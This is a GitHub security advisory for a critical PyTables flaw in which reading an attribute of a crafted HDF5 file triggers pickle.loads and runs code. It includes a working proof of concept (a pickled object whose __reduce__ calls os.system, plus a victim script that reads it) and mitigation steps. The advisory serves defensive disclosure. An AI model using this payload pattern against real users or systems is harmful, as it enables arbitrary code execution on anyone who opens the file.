---
id: "ghsa-3r7g-mq96-7hhc"
title: "GHSA-3r7g-mq96-7hhc: PyTables: Remote code execution via auto-unpickled HDF5 attributes"
aliases:
  - "GHSA-3r7g-mq96-7hhc"
  - "CVE-2026-134019"
order: 79738869
ghsa:
  id: "GHSA-3r7g-mq96-7hhc"
  severity: "CRITICAL"
  published: "2026-11-30T21:47:58Z"
  modified: "2026-11-30T21:47:58Z"
  ecosystems:
    - "PyPI"
  packages:
    - "tables"
  cwes:
    - "CWE-502"
---

# GHSA-3r7g-mq96-7hhc: PyTables: Remote code execution via auto-unpickled HDF5 attributes

| Field | Value |
| --- | --- |
| Advisory | GHSA-3r7g-mq96-7hhc |
| Aliases | CVE-2026-134019 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-502](https://cwe.mitre.org/data/definitions/502.html) |
| Published | 2026-11-30T21:47:58Z |
| Modified | 2026-11-30T21:47:58Z |
| Reviewed by GitHub | 2026-11-30T21:47:58Z |
| Published by NVD | 2026-11-24T17:18:16Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | tables | introduced 0, last_affected 3.11.1 |  |

## Details

##### Summary
PyTables stores non-primitive Python objects as pickled HDF5 attributes and, on read, auto-unpickles them using a heuristic (a `numpy.bytes_` scalar whose value ends in `b'.'` is treated as a pickle) with no allowlist and no safe unpickler. As a result, merely opening a malicious `.h5` file and reading a metadata attribute can execute attacker-controlled code. HDF5 is widely perceived as a safe, code-free data format (like `.npy` / Parquet), so consumers do not expect that reading metadata runs code.

##### Affected
`tables` (PyTables) `<= 3.12`. `pandas.read_hdf()` builds on PyTables and reads node attributes, widening reach. v3.12 keeps automatic unpickling enabled by default for compatibility; see the workaround below.

##### Root cause (`tables/attributeset.py`)
- `maybe_pickled` heuristic (~lines 326-330): any `np.bytes_` attribute ending in `b'.'` is assumed
  to be a pickle.
- `pickle.loads(value)` at ~lines 345 / 358 / 361 / 374 / 377, reached from
  `AttributeSet.__getattr__` (~308) and `AttributeSet.__getitem__` (~592).

Until v3.12 there was no opt-out. v3.12 adds `allow_pickle=False` / `ALLOW_PICKLE = False`, but automatic unpickling remains enabled by default.

##### Proof of Concept (verified on `tables==3.11.1`, Python 3.12)

`attacker.py` (crafts the file; executes nothing):

```python
import sys, os, tables

class Exploit:
    def __reduce__(self):
        return (os.system, ("touch " + sys.argv[1],))

f = tables.open_file("malicious.h5", mode="w")
f.root._v_attrs.description = Exploit()  # pickled into an HDF5 attribute
f.close()
```

`victim.py` (stock PyTables; opens the untrusted file and reads one attribute):

```python
import tables

f = tables.open_file("malicious.h5", mode="r")
desc = f.root._v_attrs.description  # triggers pickle.loads()
f.close()
```

Run:

```bash
python3 attacker.py "$PWD/SENTINEL"   # no SENTINEL yet
python3 victim.py                     # SENTINEL created => code execution
```

Observed: after crafting, no sentinel; after the victim reads one attribute, the sentinel file is created. `pip-audit` on 3.11.1 reported no known vulnerabilities. The stored pickle references `posix.system` (`os.system`), so the payload is portable and needs none of the attacker's classes on the victim side.

Attachments:

- [pytables_attacker.py](https://github.com/user-attachments/files/30632202/pytables_attacker.py)
- [pytables_victim.py](https://github.com/user-attachments/files/30632204/pytables_victim.py)

##### Impact
Opening or reading an untrusted `.h5` file (a routine operation, for example in data pipelines, ML services, notebooks, or via `pandas.read_hdf`) results in arbitrary code execution.

##### Workaround / Mitigation (v3.12)
v3.12 still unpickles automatically by default. For untrusted files, disable it per file:

```python
import tables

with tables.open_file("untrusted.h5", allow_pickle=False) as h5file:
    ...
```

or globally for newly opened files:

```python
import tables

tables.parameters.ALLOW_PICKLE = False
```

The same per-file option can be passed through pandas as `pandas.read_hdf(..., allow_pickle=False)` or `pandas.HDFStore(..., allow_pickle=False)`.

`ptdump` keeps unpickling disabled unless `--allow-pickle` is given.

##### Prior art / precedent
This mirrors numpy CVE-2019-6446 (silent pickle-on-`np.load` was accepted as a vulnerability; numpy switched `allow_pickle` to default `False`). The trigger here is very broad (any byte attribute ending in `'.'`), and attributes are ubiquitous metadata.

##### Suggested fix
v3.12 adds an explicit per-file and global opt-out (`allow_pickle=False` / `ALLOW_PICKLE = False`) and a warning when serializing pickle data. Automatic unpickling remains enabled by default for compatibility, and is expected to be disabled by default in v3.13.

## References

- WEB: <https://github.com/PyTables/PyTables/security/advisories/GHSA-3r7g-mq96-7hhc>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-134019>
- WEB: <https://github.com/PyTables/PyTables/commit/8ae7154191676c2ab12ba36450972d0be77efde3>
- PACKAGE: <https://github.com/PyTables/PyTables>
- WEB: <https://github.com/PyTables/PyTables/blob/967fb5120dffd7768bf7f3fec14b04f169335ec5/RELEASE_NOTES.rst#L156-L178>
